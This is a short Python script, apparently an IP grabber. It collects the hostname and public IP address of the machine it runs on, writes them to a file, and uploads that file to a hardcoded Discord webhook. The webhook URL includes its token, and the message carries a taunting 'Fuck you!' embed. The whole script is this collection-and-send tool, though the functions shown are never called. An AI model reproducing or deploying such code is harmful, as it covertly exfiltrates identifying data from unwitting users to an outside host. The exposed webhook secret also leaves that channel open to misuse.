from urllib.request import urlopen
import re as r
import socket
import time
from discord_webhook import DiscordWebhook, DiscordEmbed

now = time.localtime()

time = time.strftime("%H:%M:%S", now)

def scrape():
    hostname = socket.gethostname()

    data = str(urlopen('http://checkip.dyndns.com/').read())
    ip = r.compile(r'Address: (\d+\.\d+\.\d+\.\d+)').search(data).group(1)

    with open("scraped.txt", "w") as f:
        f.write(f"Hostname: {hostname}\nPublic IP: {ip}\nAt time: {time}")

def send():

    WEBHOOK_URL = "https://discord.com/api/webhooks/1583392959515332747/nuSWmbIkI5ELvRNSrjWD1h0bq8WlZVH3Rg8ByiUpl_RU6NbMTrECxh-8VKkR9JMW3Ipl"

    webhook = DiscordWebhook(WEBHOOK_URL)

    with open("scraped.txt", "r+b") as f:
        webhook.add_file(file=f.read(), filename="scraped.txt")

    embed = DiscordEmbed(title="Scraped", descrpition="Fuck you!", color="ffffff")
    embed.set_thumbnail(url="https://external-content.duckduckgo.com/iu/?u=https%3A%2F%2Fi.kym-cdn.com%2Fentries%2Ficons%2Ffacebook%2F000%2F056%2F821%2Frealtrollcover.jpg&f=1&nofb=1&ipt=1bd327995dbe373a4bce503d64bda237fd126422ec727bd4e064c516da1bfaa2&ipo=images")

    webhook.add_embed(embed)

    response = webhook.execute()

